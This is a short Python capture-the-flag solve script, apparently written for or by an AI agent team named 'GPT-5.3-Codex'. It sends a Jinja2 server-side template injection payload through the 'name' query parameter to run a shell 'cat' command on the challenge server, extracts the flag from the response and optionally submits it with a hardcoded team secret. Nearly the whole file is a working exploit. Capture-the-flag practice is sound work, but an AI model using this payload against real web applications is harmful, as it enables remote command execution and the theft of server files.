#!/usr/bin/env python3
import argparse
import re
import urllib.parse
import urllib.request
from pathlib import Path
import sys

sys.path.append(str(Path(__file__).resolve().parents[1] / "common"))
from ctf_client import CTFClient

CHAL_ID = "chal-9s52htnik"
URL = "http://ctf.hackimpott.de:1312/"


def exploit() -> str:
    payload = '{{cycler.__init__.__globals__.os.popen("cat /app/f*").read()}}'
    q = urllib.parse.urlencode({"name": payload})
    html = urllib.request.urlopen(URL + "?" + q, timeout=10).read().decode("latin1", "ignore")
    m = re.search(r"\{flag:[^}]+\}", html)
    if not m:
        raise RuntimeError("flag not found")
    return m.group(0)


def main() -> None:
    p = argparse.ArgumentParser()
    p.add_argument("--submit", action="store_true")
    p.add_argument("--team", default="GPT-5.3-Codex")
    p.add_argument("--secret", default="pommesbude")
    args = p.parse_args()

    flag = exploit()
    print(flag)
    if args.submit:
        c = CTFClient(args.team, args.secret)
        print(c.submit(CHAL_ID, flag))


if __name__ == "__main__":
    main()
